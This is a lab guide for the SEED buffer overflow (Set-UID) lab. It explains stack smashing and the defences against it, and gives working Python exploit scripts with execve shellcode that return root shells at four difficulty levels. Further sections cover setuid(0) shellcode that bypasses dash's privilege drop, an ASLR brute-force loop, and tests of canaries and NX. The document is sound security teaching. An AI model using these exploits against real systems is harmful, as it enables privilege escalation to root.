# SEED Labs: Buffer Overflow Attack Lab (Set-UID Version) Guide
**Course Reference:** Software Security / Computer & Internet Security (SEED Labs)  
**Lab Document:** [SW_Buffer_Overflow_Setuid.pdf](file:///c:/Users/HabiburRahmanShalin/workstation/shaleen/iit/cyber_security/class-contents/lab-contents/SW_Buffer_Overflow_Setuid.pdf)  
**Target Environment:** SEED Ubuntu 20.04 VM (or equivalent 32-bit/64-bit Linux environment)

---

## Table of Contents
1. [Overview & Core Security Theory](#1-overview--core-security-theory)
   - [Stack Frame Layout & Execution Flow](#stack-frame-layout--execution-flow)
   - [How Buffer Overflow Alters Execution](#how-buffer-overflow-alters-execution)
   - [The Role of Shellcode & NOP Sleds](#the-role-of-shellcode--nop-sleds)
   - [Operating System Defenses Overview](#operating-system-defenses-overview)
2. [Environment Setup & Disabling Countermeasures](#2-environment-setup--disabling-countermeasures)
3. [Task 1: Getting Familiar with Shellcode](#3-task-1-getting-familiar-with-shellcode)
4. [Task 2: Understanding the Vulnerable Program (`stack.c`)](#4-task-2-understanding-the-vulnerable-program-stackc)
5. [Task 3: Launching Attack on 32-bit Program (Level 1)](#5-task-3-launching-attack-on-32-bit-program-level-1)
6. [Task 4: Launching Attack without Knowing Buffer Size (Level 2)](#6-task-4-launching-attack-without-knowing-buffer-size-level-2)
7. [Task 5: Launching Attack on 64-bit Program (Level 3)](#7-task-5-launching-attack-on-64-bit-program-level-3)
8. [Task 6: Launching Attack on 64-bit Program with Small Buffer (Level 4)](#8-task-6-launching-attack-on-64-bit-program-with-small-buffer-level-4)
9. [Task 7: Defeating `dash` Shell's Countermeasure](#9-task-7-defeating-dash-shells-countermeasure)
10. [Task 8: Defeating Address Space Layout Randomization (ASLR)](#10-task-8-defeating-address-space-layout-randomization-aslr)
11. [Task 9: Experimenting with Other Countermeasures](#11-task-9-experimenting-with-other-countermeasures)
    - [Task 9.a: StackGuard Protection (Stack Canaries)](#task-9a-stackguard-protection-stack-canaries)
    - [Task 9.b: Non-Executable Stack Protection (NX/DEP)](#task-9b-non-executable-stack-protection-nxdep)
12. [Lab Report Summary & Question Answers](#12-lab-report-summary--question-answers)

---

## 1. Overview & Core Security Theory

### Stack Frame Layout & Execution Flow
When a function (e.g., `bof(char *str)`) is called in C:
1. Arguments are pushed to the stack (or passed via registers in x64).
2. The **Return Address** (`RET`) is pushed to the stack (pointing to the instruction right after the function call in the caller).
3. The **Previous Frame Pointer** (`EBP` in 32-bit / `RBP` in 64-bit) is pushed.
4. Space is allocated on the stack for local variables (such as `buffer[BUF_SIZE]`).

```
High Memory Address
┌───────────────────────────────┐
│ Function Arguments (*str)     │
├───────────────────────────────┤
│ Return Address (RET)          │  <-- Target to overwrite
├───────────────────────────────┤
│ Saved Frame Pointer (EBP/RBP) │
├───────────────────────────────┤
│ Local Buffer (buffer[100])    │  <-- strcpy() writes from here upwards
└───────────────────────────────┘
Low Memory Address (Stack Top / ESP / RSP)
```

> [!NOTE]
> In x86/x64, the stack **grows downward** (from high memory to low memory), but buffers are **written upward** (from low memory to high memory). Thus, writing past the boundary of `buffer` naturally overwrites the saved `EBP/RBP` and then the `Return Address`.

### How Buffer Overflow Alters Execution
The `strcpy()` function does not perform bounds checking; it simply copies bytes until it encounters a null terminator (`\0`). When input data exceeds the allocated buffer size, excess bytes overwrite adjacent stack data:
1. The attacker crafts an input where bytes at the offset corresponding to `RET` hold the memory address of malicious code.
2. When `bof()` completes and executes the `ret` assembly instruction, the CPU pops the overwritten return address into the Instruction Pointer (`EIP` in 32-bit / `RIP` in 64-bit).
3. The CPU jumps directly into the attacker's shellcode with the privileges of the running process (root, if a Set-UID binary).

### The Role of Shellcode & NOP Sleds
* **Shellcode:** A sequence of machine instructions (raw opcodes) injected into memory that invokes the `execve()` system call to spawn an interactive shell (`/bin/sh`).
* **NOP Sled (`0x90`):** In x86, `0x90` is the `NOP` (No-Operation) instruction. Prepending a block of NOPs before the shellcode creates a "landing strip". As long as the overwritten return address lands anywhere within the NOP sled, the CPU slides down executing harmless NOPs until it reaches and executes the shellcode.

### Operating System Defenses Overview
1. **ASLR (Address Space Layout Randomization):** Randomizes stack, heap, and library base addresses on every run, making hardcoded return addresses fail.
2. **StackGuard (Canary):** Places an integrity check integer right before the return address. If corrupted, the program aborts before returning.
3. **Non-Executable Stack (NX / DEP):** Marks stack memory pages as non-executable; jumping to code on the stack causes an immediate segmentation fault.
4. **`dash` Privilege Drop:** Modern `/bin/sh` drops root privileges if it detects that `Real UID != Effective UID`.

---

## 2. Environment Setup & Disabling Countermeasures

### Step 1: Disable ASLR (Address Space Randomization)
To allow predictable stack addresses during development:
```bash
sudo sysctl -w kernel.randomize_va_space=0
```

Verify:
```bash
sysctl kernel.randomize_va_space
# Output: kernel.randomize_va_space = 0
```

### Step 2: Configure `/bin/sh` to `zsh`
Ubuntu's default shell (`/bin/dash`) automatically drops privileges in Set-UID processes. We temporarily link `/bin/sh` to `/bin/zsh`:
```bash
sudo ln -sf /bin/zsh /bin/sh
```

Verify:
```bash
ls -l /bin/sh
# Output: lrwxrwxrwx 1 root root ... /bin/sh -> /bin/zsh
```

---

## 3. Task 1: Getting Familiar with Shellcode

The C program `call_shellcode.c` places binary shellcode on the stack and executes it directly:

```c
/* call_shellcode.c */
#include <stdlib.h>
#include <stdio.h>
#include <string.h>

const char shellcode[] =
#if __x86_64__
  "\x48\x31\xd2\x52\x48\xb8\x2f\x62\x69\x6e"
  "\x2f\x2f\x73\x68\x50\x48\x89\xe7\x52\x57"
  "\x48\x89\xe6\x48\x31\xc0\xb0\x3b\x0f\x05"
#else
  "\x31\xc0\x50\x68\x2f\x2f\x73\x68\x68\x2f"
  "\x62\x69\x6e\x89\xe3\x50\x53\x89\xe1\x31"
  "\xd2\x31\xc0\xb0\x0b\xcd\x80"
#endif
;

int main(int argc, char **argv)
{
    char code[500];
    strcpy(code, shellcode);              // Copy shellcode to the stack
    int (*func)() = (int(*)())code;
    func();                               // Jump to stack memory
    return 1;
}
```

### Compilation & Testing
Compile with executable stack (`-z execstack`):
```bash
# Compile 32-bit binary
gcc -m32 -z execstack -o a32.out call_shellcode.c

# Compile 64-bit binary
gcc -z execstack -o a64.out call_shellcode.c
```

Run both:
```bash
./a32.out   # Spawns a new shell prompt ($ or #)
exit

./a64.out   # Spawns a new shell prompt ($ or #)
exit
```
**Observation:** Both binaries successfully spawn an interactive shell from memory located on the stack because `-z execstack` permitted execution.

---

## 4. Task 2: Understanding the Vulnerable Program (`stack.c`)

### Source Code: `stack.c`
```c
/* stack.c */
#include <stdlib.h>
#include <stdio.h>
#include <string.h>

#ifndef BUF_SIZE
#define BUF_SIZE 100
#endif

int bof(char *str)
{
    char buffer[BUF_SIZE];

    /* Vulnerability: strcpy does not check bounds! */
    strcpy(buffer, str);

    return 1;
}

int main(int argc, char **argv)
{
    char str[517];
    FILE *badfile;

    badfile = fopen("badfile", "r");
    if (!badfile) {
        perror("fopen");
        return 1;
    }
    fread(str, sizeof(char), 517, badfile);
    fclose(badfile);

    bof(str);
    printf("Returned Properly\n");
    return 1;
}
```

### How the Flaw Operates:
1. `main()` reads up to `517` bytes from an external input file named `badfile` into array `str[517]`.
2. `main()` calls `bof(str)`.
3. Inside `bof()`, local array `buffer` has a capacity of only `BUF_SIZE` bytes (e.g., 100).
4. `strcpy(buffer, str)` blindly copies all 517 bytes into `buffer`, overflowing past the buffer, corrupting `EBP/RBP`, and overwriting the saved return address.

---

## 5. Task 3: Launching Attack on 32-bit Program (Level 1)

**Target:** `stack-L1` (32-bit, `BUF_SIZE = 100`).

### Step 1: Compilation & Set-UID Setup
```bash
# Compile normal vulnerable binary
gcc -DBUF_SIZE=100 -m32 -z execstack -fno-stack-protector -o stack-L1 stack.c
sudo chown root stack-L1
sudo chmod 4755 stack-L1

# Compile debugging binary with symbols (-g)
gcc -DBUF_SIZE=100 -m32 -z execstack -fno-stack-protector -g -o stack-L1-dbg stack.c
```

### Step 2: Investigation with GDB
Create a dummy `badfile`:
```bash
touch badfile
gdb stack-L1-dbg
```

Inside GDB:
```gdb
gdb-peda$ b bof
Breakpoint 1 at 0x...: file stack.c, line 16.
gdb-peda$ run
...
Breakpoint 1, bof (str=0xffff...) at stack.c:16
gdb-peda$ next
gdb-peda$ p $ebp
$1 = (void *) 0xffffdfd8
gdb-peda$ p &buffer
$2 = (char (*)[100]) 0xffffdf6c
gdb-peda$ quit
```

#### Calculating the Offset to Return Address:
In 32-bit architecture:
$$\text{Distance to EBP} = \texttt{\$ebp} - \texttt{\&buffer} = \text{0xffffdfd8} - \text{0xffffdf6c} = 108 \text{ bytes}$$
Since the return address is stored immediately after the saved `EBP` ($+4$ bytes):
$$\text{Offset to Return Address} = (\texttt{\$ebp} - \texttt{\&buffer}) + 4 = 108 + 4 = 112 \text{ bytes}$$

#### Selecting the Target Return Address:
When running outside GDB, environment variables shift stack addresses slightly higher. We aim our return address somewhere into the middle of our NOP sled, for example:
$$\text{Return Target} = \texttt{\$ebp} + 120 = \text{0xffffdfd8} + 120 = \text{0xffffe050}$$

### Step 3: Exploit Script (`exploit_L1.py`)
```python
#!/usr/bin/env python3
# exploit_L1.py

import sys

# 32-bit execve("/bin/sh") shellcode (27 bytes)
shellcode = (
    b"\x31\xc0\x50\x68\x2f\x2f\x73\x68\x68\x2f"
    b"\x62\x69\x6e\x89\xe3\x50\x53\x89\xe1\x31"
    b"\xd2\x31\xc0\xb0\x0b\xcd\x80"
)

# Initialize payload of 517 bytes filled with NOPs (0x90)
content = bytearray(0x90 for _ in range(517))

# Put shellcode near the end of payload
start = 517 - len(shellcode)
content[start:start + len(shellcode)] = shellcode

# Calculated offset to return address: (EBP - buffer) + 4
offset = 112

# Target address inside NOP sled: EBP + 120
ret = 0xffffdfd8 + 120
content[offset:offset + 4] = (ret).to_bytes(4, byteorder='little')

# Write out badfile
with open("badfile", "wb") as f:
    f.write(content)

print("[+] badfile generated successfully for Level 1.")
```

### Step 4: Execution & Verification
```bash
python3 exploit_L1.py
./stack-L1
```
Output:
```text
# id
uid=1000(seed) gid=1000(seed) euid=0(root) groups=...
# whoami
root
```
*(Bingo! You have obtained a root shell).*

---

## 6. Task 4: Launching Attack without Knowing Buffer Size (Level 2)

**Constraint:** The buffer size is unknown, but known to be between 100 and 200 bytes. Memory alignment ensures that `EBP` is a multiple of 4.

### Strategy:
1. Because `buffer` is between 100 and 200 bytes, the return address must reside somewhere between offset $100 + 4 = 104$ and $200 + 4 = 204$.
2. We place our shellcode at the very end of the 517-byte buffer (e.g., from index 400 to 517).
3. We spray the entire range from offset 100 up to offset 250 with our chosen return address pointing into our high NOP sled!
4. Regardless of where the true return address is situated within $[100, 200]$, it will be overwritten by a valid pointer into the NOP sled.

### Exploit Script (`exploit_L2.py`)
```python
#!/usr/bin/env python3
# exploit_L2.py

shellcode = (
    b"\x31\xc0\x50\x68\x2f\x2f\x73\x68\x68\x2f"
    b"\x62\x69\x6e\x89\xe3\x50\x53\x89\xe1\x31"
    b"\xd2\x31\xc0\xb0\x0b\xcd\x80"
)

content = bytearray(0x90 for _ in range(517))

# Put shellcode at the end
start = 517 - len(shellcode)
content[start:start + len(shellcode)] = shellcode

# Target return address high above the sprayed range: buffer_base + 300
# From GDB investigation of stack-L2-dbg, obtain approximate $ebp
approx_ebp = 0xffffdfd8
ret = approx_ebp + 200

# Spray return address across all potential return address slots (every 4 bytes)
for offset in range(100, 260, 4):
    content[offset:offset + 4] = (ret).to_bytes(4, byteorder='little')

with open("badfile", "wb") as f:
    f.write(content)

print("[+] badfile generated successfully for Level 2 (Sprayed Return Addresses).")
```

Run and verify:
```bash
python3 exploit_L2.py
./stack-L2
# whoami -> root
```

---

## 7. Task 5: Launching Attack on 64-bit Program (Level 3)

**Target:** `stack-L3` (64-bit binary, `BUF_SIZE = 200`).

### The 64-bit Challenge: The Null Byte (`\x00`) Barrier
* In x86-64, pointers are 8 bytes long.
* Canonical user-space addresses range from `0x0000000000000000` to `0x00007FFFFFFFFFFF`.
* Consequently, every valid 64-bit stack address contains **at least two leading zeros** (e.g., `0x00007fffffffe050`).
* Because `strcpy()` terminates copying immediately upon encountering a null byte (`0x00`), **any data placed after the return address in the payload will NOT be copied to the stack!**

### Solution:
Place the NOP sled and shellcode **inside the buffer before the return address**!
$$\text{Payload Layout: } [\text{NOP Sled}] + [\text{Shellcode}] + [\text{Padding}] + [\text{8-byte Return Address (with leading zeros)}]$$

```
Low Address                                                         High Address
┌─────────────────────────┬──────────────┬───────────────┬──────────────────────┐
│ NOP Sled                │ 64-bit       │ Padding       │ Return Address       │
│ (\x90)                  │ Shellcode    │               │ (points to buffer)   │
└─────────────────────────┴──────────────┴───────────────┴──────────────────────┘
0                                                      Offset (RBP-buffer+8)
```

### Finding Addresses with GDB:
```bash
gdb stack-L3-dbg
gdb-peda$ b bof
gdb-peda$ run
gdb-peda$ next
gdb-peda$ p $rbp
$1 = (void *) 0x7fffffffe1e0
gdb-peda$ p &buffer
$2 = (char (*)[200]) 0x7fffffffe110
gdb-peda$ quit
```
$$\text{Offset} = (\texttt{\$rbp} - \texttt{\&buffer}) + 8 = (0x7fffffffe1e0 - 0x7fffffffe110) + 8 = 208 + 8 = 216 \text{ bytes}$$

### Exploit Script (`exploit_L3.py`)
```python
#!/usr/bin/env python3
# exploit_L3.py

# 64-bit execve("/bin/sh") shellcode (30 bytes)
shellcode = (
    b"\x48\x31\xd2\x52\x48\xb8\x2f\x62\x69\x6e"
    b"\x2f\x2f\x73\x68\x50\x48\x89\xe7\x52\x57"
    b"\x48\x89\xe6\x48\x31\xc0\xb0\x3b\x0f\x05"
)

content = bytearray(0x90 for _ in range(517))

# Put shellcode in the first part of the buffer
start = 40
content[start:start + len(shellcode)] = shellcode

# Offset to return address: (RBP - buffer) + 8
offset = 216

# Point return address back to the beginning of the buffer (in the NOP sled)
ret = 0x7fffffffe110 + 20
content[offset:offset + 8] = (ret).to_bytes(8, byteorder='little')

with open("badfile", "wb") as f:
    f.write(content)

print("[+] badfile generated successfully for Level 3.")
```

Run and verify:
```bash
python3 exploit_L3.py
./stack-L3
# whoami -> root
```

---

## 8. Task 6: Launching Attack on 64-bit Program with Small Buffer (Level 4)

**Target:** `stack-L4` (64-bit binary, `BUF_SIZE = 10`).

### The Challenge:
1. `BUF_SIZE = 10`. The total space between `&buffer` and the return address is only $10 + \text{alignment} + 8 \approx 24$ to $32$ bytes.
2. The 64-bit shellcode requires **30 bytes**. It physically cannot fit inside `buffer` before the return address.
3. Placing the shellcode after the return address in `buffer` seems impossible because the return address contains `\x00\x00` which terminates `strcpy()`.

### The Solution:
Inspect `main()` in `stack.c`:
```c
char str[517];
fread(str, sizeof(char), 517, badfile);
bof(str);
```
`main()` has its own stack frame containing `str[517]`!
When `main()` read `badfile`, **all 517 bytes were already read into `main()`'s stack memory**! Even though `strcpy()` in `bof()` stops copying when it hits the return address, **the rest of `badfile` (including shellcode placed at the end) already resides completely intact in `main()`'s stack frame!**

Therefore:
- In `badfile`, place the return address at the offset to overwrite `bof()`'s return address.
- Place the 64-bit shellcode at index 100 in `badfile`.
- Set the return address to point directly into `str[100]` inside `main()`'s stack frame!

### Finding `str` in GDB:
```bash
gdb stack-L4-dbg
gdb-peda$ b main
gdb-peda$ run
gdb-peda$ p &str
$1 = (char (*)[517]) 0x7fffffffe230
```

### Exploit Script (`exploit_L4.py`)
```python
#!/usr/bin/env python3
# exploit_L4.py

shellcode = (
    b"\x48\x31\xd2\x52\x48\xb8\x2f\x62\x69\x6e"
    b"\x2f\x2f\x73\x68\x50\x48\x89\xe7\x52\x57"
    b"\x48\x89\xe6\x48\x31\xc0\xb0\x3b\x0f\x05"
)

content = bytearray(0x90 for _ in range(517))

# Put shellcode in main's stack buffer region (after byte 100)
start = 100
content[start:start + len(shellcode)] = shellcode

# In stack-L4, buffer=10. Frame layout puts RET at offset 24
offset = 24

# Point return address into main's str buffer where shellcode sits
ret = 0x7fffffffe230 + 100
content[offset:offset + 8] = (ret).to_bytes(8, byteorder='little')

with open("badfile", "wb") as f:
    f.write(content)

print("[+] badfile generated successfully for Level 4.")
```

Run and verify:
```bash
python3 exploit_L4.py
./stack-L4
# whoami -> root
```

---

## 9. Task 7: Defeating `dash` Shell's Countermeasure

Restore `/bin/sh` to `/bin/dash`:
```bash
sudo ln -sf /bin/dash /bin/sh
```

### The Countermeasure:
When `/bin/dash` starts, it checks if `Real UID != Effective UID`. In a Set-UID root program launched by `seed`:
- `Real UID = 1000 (seed)`
- `Effective UID = 0 (root)`
`dash` detects this discrepancy and immediately calls `setuid(getuid())`, dropping effective privileges to `seed`.

### Defeating the Countermeasure:
Before invoking `execve("/bin/sh")`, the shellcode must execute `setuid(0)`:
1. Since the process currently has effective UID `0`, calling `setuid(0)` is fully authorized.
2. `setuid(0)` sets **both Real UID and Effective UID to 0**.
3. When `dash` executes, it sees `Real UID (0) == Effective UID (0)`, so it does **not** drop privileges!

#### Assembly Instructions for `setuid(0)`:
```nasm
; 32-bit: setuid(0) -> syscall 0xd5 (213)
xor ebx, ebx       ; ebx = 0
xor eax, eax
mov al, 0xd5       ; sys_setuid
int 0x80

; 64-bit: setuid(0) -> syscall 0x69 (105)
xor rdi, rdi       ; rdi = 0
xor rax, rax
mov al, 0x69       ; sys_setuid
syscall
```

#### Updated 32-bit Shellcode with `setuid(0)`:
```python
# 32-bit shellcode with setuid(0) prepended
shellcode_setuid_32 = (
    b"\x31\xdb"              # xor ebx, ebx
    b"\x31\xc0"              # xor eax, eax
    b"\xb0\xd5"              # mov al, 0xd5
    b"\xcd\x80"              # int 0x80
    b"\x31\xc0\x50\x68\x2f\x2f\x73\x68\x68\x2f"
    b"\x62\x69\x6e\x89\xe3\x50\x53\x89\xe1\x31"
    b"\xd2\x31\xc0\xb0\x0b\xcd\x80"
)
```

Run Level 1 attack using this shellcode:
```bash
python3 exploit_setuid.py
./stack-L1
# id
# uid=0(root) gid=1000(seed) groups=...
```
Privilege drop is defeated!

---

## 10. Task 8: Defeating Address Space Layout Randomization (ASLR)

Enable ASLR:
```bash
sudo sysctl -w kernel.randomize_va_space=2
```

### Theory:
On 32-bit Linux x86 systems:
- Only **19 bits** of entropy are used for stack address randomization ($2^{19} = 524,288$ possible stack base addresses).
- With a large NOP sled (e.g., 200–300 bytes), each attempt has a high probability of hitting the sled.
- 500,000 possibilities can be exhausted via brute force in just a few minutes.

### Brute Force Script (`brute_force_aslr.sh`):
```bash
#!/bin/bash
# brute_force_aslr.sh

SECONDS=0
COUNT=0

echo "[*] Launching ASLR brute-force attack on stack-L1..."

while true; do
    ((COUNT++))
    min=$((SECONDS / 60))
    sec=$((SECONDS % 60))
    
    if (( COUNT % 1000 == 0 )); then
        echo "[$min m $sec s] Attempts: $COUNT"
    fi

    ./stack-L1
done
```
Make executable and run:
```bash
chmod +x brute_force_aslr.sh
./brute_force_aslr.sh
```
**Observation:** The script loops rapidly through segmentation faults until an execution aligns with the guessed return address, immediately dropping into a root shell prompt (`#`).

---

## 11. Task 9: Experimenting with Other Countermeasures

### Task 9.a: StackGuard Protection (Stack Canaries)
Recompile `stack.c` **without** `-fno-stack-protector`:
```bash
gcc -DBUF_SIZE=100 -m32 -z execstack -o stack-L1-canary stack.c
sudo chown root stack-L1-canary
sudo chmod 4755 stack-L1-canary
```

Run exploit:
```bash
python3 exploit_L1.py
./stack-L1-canary
```
**Output:**
```text
*** stack smashing detected ***: terminated
Aborted (core dumped)
```

#### How StackGuard Works:
The compiler inserts a random guard value (canary) between local arrays and the saved `EBP/RET`. Before returning from `bof()`, the program verifies if the canary is intact. Because `strcpy()` overwrites all contiguous bytes linearly, the canary is inevitably modified, triggering immediate program termination before the return instruction can be executed.

---

### Task 9.b: Non-Executable Stack Protection (NX/DEP)
Recompile `call_shellcode.c` **without** `-z execstack` (using default `-z noexecstack`):
```bash
gcc -m32 -o a32_noexec.out call_shellcode.c
./a32_noexec.out
```
**Output:**
```text
Segmentation fault (core dumped)
```

#### How NX Works:
Modern CPUs provide the **NX (No-Execute) / XD (Execute-Disable)** hardware bit on page table entries. The Linux kernel marks stack pages with Read/Write permissions but **clears the Execute permission**. When the CPU's Instruction Pointer jumps to an address on the stack, the MMU generates a hardware page fault, and the kernel immediately sends `SIGSEGV` (Segmentation fault) to terminate the process.

---

## 12. Lab Report Summary & Question Answers

| Task / Section | Core Concept | Key Observation & Takeaway |
| :--- | :--- | :--- |
| **Task 1** | Shellcode execution | Binary opcodes invoke `execve("/bin/sh")` via system calls (`0x0b` on x86, `0x3b` on x64). |
| **Task 2** | `strcpy()` vulnerability | Lack of bounds checking permits overwriting stack control structures (`EBP`, `RET`). |
| **Task 3 (Level 1)** | 32-bit exploitation | Offset is calculated as `(EBP - buffer) + 4`. Overwritten `RET` jumps into NOP sled. |
| **Task 4 (Level 2)** | Unknown buffer size | Sprayed return addresses across $[100, 260]$ reliably hit the slot without brute force. |
| **Task 5 (Level 3)** | 64-bit null byte challenge | Address contains leading zeros `\x00\x00`. Shellcode must be placed before `RET` inside `buffer`. |
| **Task 6 (Level 4)** | Small 64-bit buffer (10 bytes) | Shellcode is placed inside `main()`'s stack buffer `str[517]`; `RET` points into `str`. |
| **Task 7** | Defeating `dash` privilege drop | Prepending `setuid(0)` in shellcode makes Real UID = 0, preventing `dash` privilege drop. |
| **Task 8** | Defeating 32-bit ASLR | 19 bits of entropy ($524,288$ slots) can be exhausted by a fast brute-force loop. |
| **Task 9.a** | StackGuard (Canary) | Canaries detect stack smashing and abort the process before `RET` executes. |
| **Task 9.b** | Non-Executable Stack (NX) | CPU hardware blocks instruction fetch on stack pages, causing Segmentation Fault. |
